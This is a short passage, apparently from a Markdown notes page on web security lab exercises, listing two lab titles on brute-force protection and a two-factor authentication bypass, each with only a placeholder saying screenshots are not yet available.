<summary>13. Broken brute-force protection, multiple credentials per request</summary>
**Screenshots:

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>14. 2FA bypass using a brute-force attack</summary>
**Screenshots:

*No screenshots available yet for this section, maybe next time*

</details>